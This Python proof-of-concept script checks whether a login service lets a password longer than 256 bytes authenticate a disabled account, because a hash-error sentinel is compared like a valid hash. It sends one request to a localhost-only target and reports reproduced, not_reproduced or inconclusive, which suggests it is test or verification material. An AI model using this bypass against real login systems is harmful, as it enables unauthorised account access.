"""DoubleTake: a >256-byte password logs in to the disabled account (hash-error
sentinel compared like a valid hash).

Single-target three-state PoC: argv[1] is the base URL (127.0.0.1 only). Prints
reproduced (exit 0), not_reproduced (exit 1) or inconclusive (exit 2).
"""
import json
import secrets
import sys
import urllib.error
import urllib.request


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else ""


def call(method, path, user=None, body=None):
    """(status, parsed JSON or text, headers) of one request to BASE; raises OSError
    when the service does not answer."""
    data = None if body is None else json.dumps(body).encode()
    headers = {"Content-Type": "application/json"} if data is not None else {}
    if user:
        headers["Authorization"] = "Bearer tok_" + user
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with _OPENER.open(req, timeout=10) as resp:
            status, raw, hdrs = resp.status, resp.read(), resp.headers
    except urllib.error.HTTPError as exc:
        status, raw, hdrs = exc.code, exc.read(), exc.headers
    text = raw.decode("utf-8", "replace")
    try:
        return status, json.loads(text), hdrs
    except ValueError:
        return status, text, hdrs


def attack():
    s, body, _ = call("POST", "/legacy-login", None,
                      {"account": "disabled-worker", "password": "A" * 300})
    return s == 200 and body.get("authenticated") is True


def verdict(word):
    print(word)
    sys.exit({"reproduced": 0, "not_reproduced": 1, "inconclusive": 2}[word])


def main():
    if not BASE.startswith("http://127.0.0.1:"):
        verdict("inconclusive")
    try:
        reproduced = attack()
    except (OSError, ValueError, KeyError, TypeError):
        verdict("inconclusive")
    verdict("reproduced" if reproduced else "not_reproduced")


main()
